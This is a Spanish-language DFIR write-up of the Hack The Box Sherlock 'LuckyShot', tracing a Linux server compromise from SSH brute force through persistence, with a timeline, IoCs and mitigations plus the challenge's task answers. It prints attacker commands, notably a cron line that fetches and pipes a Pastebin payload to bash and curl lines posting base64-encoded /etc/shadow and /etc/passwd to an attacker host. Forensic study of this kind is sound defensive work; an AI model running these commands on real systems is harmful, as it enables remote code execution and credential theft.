---

title: "Análisis Forense de un Servidor Linux Comprometido - HTB Sherlock: LuckyShot"
date: 2026-05-21
draft: false
tags: ["DFIR", "BlueTeam", "LinuxForensic"]
description: "DFIR en Linux"

---

&ensp;

![Fig 1](1.png)

&ensp;

&ensp;


## El incidente:

El gerente de TI de Techniqua-Solutions Corp es responsable de la gestión de la infraestructura de la empresa. Como parte de su trabajo diario, accede frecuentemente a los servidores y estaciones de trabajo de la compañía. Una mañana, descubrió que faltaban varios archivos críticos de la empresa, mientras que otros habían sido modificados o reemplazados por archivos desconocidos. Preocupado por una posible brecha de seguridad, informó del problema al equipo de seguridad. Como analistas de respuesta a incidentes, realizaremos un análisis forense digital sobre la imagen provista del sistema afectado (apodado `LuckyShot`).

A través de esta investigación, rastrearemos el ciclo de vida completo del ataque: desde el acceso inicial mediante fuerza bruta automatizada, pasando por el volcado de credenciales y exfiltración de datos, hasta el establecimiento de múltiples mecanismos de persistencia avanzados y el robo final de la base de datos de contraseñas del sistema `(/etc/shadow)`.

"Este análisis se realizó resolviendo el escenario LuckyShot de Hack The Box. Para los entusiastas de la plataforma, he incluido marcadores de las Tasks correspondientes al final de cada fase para facilitar el seguimiento del reto."



&ensp;

&ensp;

## 🔍 Detalles del Entorno Técnico


 - `Sistema Objetivo`: Servidor Linux (LuckyShot)

 - `Dirección IP del Atacante`: 192.168.161.198 (Asociado al usuario kali e infraestructura remota)

 - `Cuenta Comprometida`: administrator (con privilegios de sudo)

 - `Impacto`: Exfiltración de archivos confidenciales, despliegue de malware, creación de usuarios no autorizados y filtración del archivo shadow.


&ensp;

&ensp;

## 🛠️ Metodología de Investigación y Análisis Fase por Fase


## Fase 1: Vector de Acceso Inicial y Auditoría de Red

La investigación comenzó analizando el estado de la red y las reglas del firewall para determinar cómo el atacante logró conectarse al servidor. Al inspeccionar el archivo de configuración `ufw_status_verbose.txt`, identificamos una mala práctica en la configuración de seguridad:

![Fig 2](2.png)

 - El servicio `SSH (Puerto 22)` se encontraba expuesto al internet global (`Anywhere`), permitiendo que cualquier entidad externa realizara intentos de conexión sin restricciones.

&ensp;

&ensp;

## Fase 2: Análisis de Logs de Autenticación (auth.log)

Con el puerto 22 expuesto, procedimos a auditar `/var/log/auth.log`. Identificamos un ataque masivo y automatizado de Fuerza Bruta SSH dirigido inicialmente contra la cuenta root desde la IP externa 192.168.161.198:


![Fig 3](3.png)

&ensp;

Al filtrar por inicios de sesión exitosos (`Accepted password`), descubrimos que el atacante pivotó su objetivo hacia la cuenta administrator, logrando el acceso exitoso:

![Fig 4](4.png)

 - Timestamp del Primer Acceso: `2025-02-10 19:39:03`

&ensp;


```text
📌 Resolución de Tasks HTB relacionadas:

   - Task 1 (Method used for access): SSH Brute Force

   - Task 2 (Timestamp of successful login): 2025-02-10 19:39:03

   - Task 3 (Compromised user account): administrator
```


&ensp;

&ensp;

---


&ensp;

&ensp;


## Fase 3: Post-Explotación y Reconocimiento

Una vez dentro del sistema, el historial de comandos (`.bash_history`) reveló las acciones de reconocimiento del atacante. El primer comando ejecutado para verificar sus capacidades de privilegios en el entorno fue:

![Fig 5](5.png)

Al confirmar que la cuenta pertenecía a un grupo con capacidad de escalada, el atacante procedió a ejecutar comandos como root utilizando sudo.


&ensp;


```text
📌 Resolución de Tasks HTB relacionadas:

 - Task 4 (Command executed to check user privileges): groups administrator
```


&ensp;

&ensp;

---

&ensp;

&ensp;


## **Fase 4: Volcado de Credenciales (Credential Dumping)**

Para expandir su control, el adversario instaló dependencias del sistema (`git y python3-pip`) para clonar y preparar un recolector automatizado de credenciales en el directorio temporal:

![Fig 6](6.png)

![Fig 7](7.png)

&ensp;

 - Herramienta Utilizada: `LaZagne`, un script de código abierto diseñado para extraer contraseñas almacenadas en múltiples subsistemas y memorias del sistema operativo.

&ensp;


```text
📌 Resolución de Tasks HTB relacionadas:

   - Task 5 (First tool downloaded to extract credentials): LaZagne.
```


&ensp;

&ensp;

---


&ensp;

&ensp;


## Fase 5: Exfiltración de Datos Inicial

El atacante localizó archivos críticos con extensiones de texto plano y utilizó herramientas nativas del sistema para exfiltrarlos de forma cifrada hacia su propia infraestructura:

![Fig 8](8.png)

 - Identidad del Atacante: A través de la sintaxis del comando, confirmamos que el usuario en la máquina remota es `kali` y el hostname es `kali`.

&ensp;


```text
📌 Resolución de Tasks HTB relacionadas:

    - Task 6 (Command-line tool used for exfiltration): scp.

    - Task 7 (IP address of the remote machine): 192.168.161.198.
```

&ensp;

&ensp;

---


&ensp;

&ensp;


## Fase 6: Persistencia Oculta (Mecanismo 1: Backdoor en Shell)

El análisis del archivo .bashrc en el directorio del usuario root (`root/root/.bashrc`) reveló una línea maliciosa inyectada en el fondo (Línea 100):

![Fig 9](9.png)

- El atacante utilizó `ncat` para levantar un oyente (listener) en segundo plano en el puerto `7575`. Cada vez que un usuario interactúe con una shell no interactiva de Bash, el puerto se abrirá automáticamente para servir de puerta trasera.

&ensp;

```text
📌 Resolución de Tasks HTB relacionadas:

    - Task 8 (Name of the file that starts the listener on the lowest port): .bashrc
```

&ensp;

&ensp;

---

&ensp;

&ensp;


## Fase 7: Creación de Cuenta para Persistencia (Mecanismo 2: Nuevo Usuario)

Para garantizar el reingreso sin depender de la cuenta comprometida original, el atacante utilizó comandos de administración para registrar una nueva cuenta legítima en el sistema:

![Fig 10](10.png)

 - Usuario Creado: `Regev`
 - Timestamp de Creación: `2025-02-10 20:11:21` (Identificado mediante la correlación de eventos en auth.log).

&ensp;

```text
📌 Resolución de Tasks HTB relacionadas:

   - Task 9 (Username and hostname associated with the attacker): kali / kali

   - Task 10 (Name of the created user for persistence): Regev

   - Task 11 (Exact timestamp when the new user was created): 2025-02-10 20:11:21

```

&ensp;

&ensp;

---

&ensp;

&ensp;


## Fase 8: Persistencia y Ejecución de Malware (Mecanismo 3: Tarea Programada)

El atacante ejecutó un script malicioso inicial denominado `sys_monitor.sh` (con hash SHA1: 3ae5dea716a4f7bfb18046bfba0553ea01021c75). Este script configuró una tarea programada maliciosa dentro del directorio de persistencia de Linux en `/etc/cron.d/syscheck`.

El archivo contenía el siguiente comando diseñado para evadir detecciones y descargar código remoto dinámico:

![Fig 11](11.png)


&ensp;

```text
 📌 Resolución de Tasks HTB relacionadas:

   - Task 12 (SHA1 hash of the malicious script): 3ae5dea716a4f7bfb18046bfba0553ea01021c75

   - Task 13 (Full command responsible for retrieving the remote payload): command -v curl >/dev/null 2>&1 || (apt update && apt install -y curl) && curl -fsSL https://pastebin.com/raw/SAuEez0S | rev | base64 -d | bash

```
&ensp;

---

&ensp;

&ensp;

## Fase 9: Deofuscación del Payload y Exfiltración de la Base de Datos de Hashes

Al extraer y analizar la cadena alojada en el servicio legítimo Pastebin (https://pastebin.com/raw/SAuEez0S), descubrimos que el atacante aplicó una técnica de ofuscación simple (Inversión de caracteres de derecha a izquierda + Codificación Base64).

![Fig 12](12.png)


&ensp;

Al aplicar el proceso inverso en nuestra terminal de análisis forense:

![Fig 13](13.png)

&ensp;

Logramos obtener los comandos finales que el malware ejecutó directamente en la memoria del servidor para extraer los archivos más sensibles del sistema operativo:

```bash
base64 /etc/shadow | curl -X POST -d @- http://192.168.161.198/steal.php
base64 /etc/passwd | curl -X POST -d @- http://192.168.161.198/steal.php
```

 - Impacto Final: El atacante logró robar de forma exitosa los hashes de las contraseñas de todos los usuarios del sistema (`/etc/shadow`), permitiéndole realizar un craqueo offline de las mismas.

&ensp;


```text
 📌 Resolución de Tasks HTB relacionadas:

   - Task 14 (Command ran to extract the more sensitive file): base64 /etc/shadow | curl -X POST -d @- http://192.168.161.198/steal.php
```

&ensp;

&ensp;


---

&ensp; 

&ensp;

## 📊 Línea de Tiempo de los Eventos (Timeline)

&ensp;

| Timestamp (UTC/Local) | Fuente del Artefacto | Descripción del Evento |
| :--- | :--- | :--- |
| **2025-02-10 19:38:19** | `/var/log/auth.log` | Inicio del ataque automatizado de fuerza bruta SSH desde la IP `192.168.161.198`. |
| **2025-02-10 19:39:03** | `/var/log/auth.log` | **Acceso Inicial:** Autenticación exitosa en la cuenta `administrator`. |
| **2025-02-10 19:44:41** | `.bash_history` | Ejecución de `groups administrator` e instalación de dependencias de software (`git`). |
| **2025-02-10 19:45:32** | `.bash_history` | Despliegue y ejecución de la herramienta de dumping de credenciales `LaZagne`. |
| **2025-02-10 ~Post-dump** | `.bash_history` | Exfiltración de archivos confidenciales (`Passwords_Backup.txt`) vía `scp` a la IP atacante. |
| **2025-02-10 20:11:19** | `/var/log/auth.log` | Ejecución del script malicioso `./sys_monitor.sh` con privilegios de root. |
| **2025-02-10 20:11:21** | `/var/log/auth.log` | **Persistencia:** Creación de la cuenta de usuario no autorizada `Regev`. |
| **2025-02-10 ~Post-Pers** | `/etc/cron.d/syscheck` | Activación de la tarea cron que descarga y ejecuta el payload de Pastebin para robar `/etc/shadow`. |

&ensp;

&ensp;

---

&ensp;

&ensp;

## 🛡️ Indicadores de Compromiso (IoCs)


`Direcciones IP enemigas`: 192.168.161.198

`Nombres de Usuario de Persistencia`: Regev

 `URLs Maliciosas`:

   - https://pastebin.com/raw/SAuEez0S

   - http://192.168.161.198/steal.php

 `Archivos Modificados/Creados`:

   - /tmp/sys_monitor.sh (SHA1: 3ae5dea716a4f7bfb18046bfba0553ea01021c75)

   - /root/.bashrc (Modificado con oyente ncat)

   - /etc/cron.d/syscheck (Tarea programada maliciosa)


&ensp;

---

&ensp;

&ensp;

## 💡 Lecciones Aprendidas y Recomendaciones de Mitigación

1. Defensa Perimetral Deficiente: Nunca se debe permitir el acceso SSH entrante desde cualquier IP (Anywhere). Se debe restringir el puerto 22 únicamente a subredes de gestión interna o rangos VPN corporativos confiables.

2. Ausencia de Bloqueo ante Fuerza Bruta: Es imperativo implementar herramientas como Fail2Ban o CrowdSec para bloquear de forma automatizada las direcciones IP que generen múltiples fallas de autenticación consecutivas.

3. Mapeo de Tareas Cron: Se debe establecer un monitoreo continuo sobre directorios de tareas del sistema como /etc/cron.d/ para alertar ante la creación de scripts que utilicen herramientas de red (curl, wget) hacia dominios o IPs externas no listadas en la línea base de la empresa.


&ensp;

&ensp;

&ensp;


   ![Fig 14](14.png)
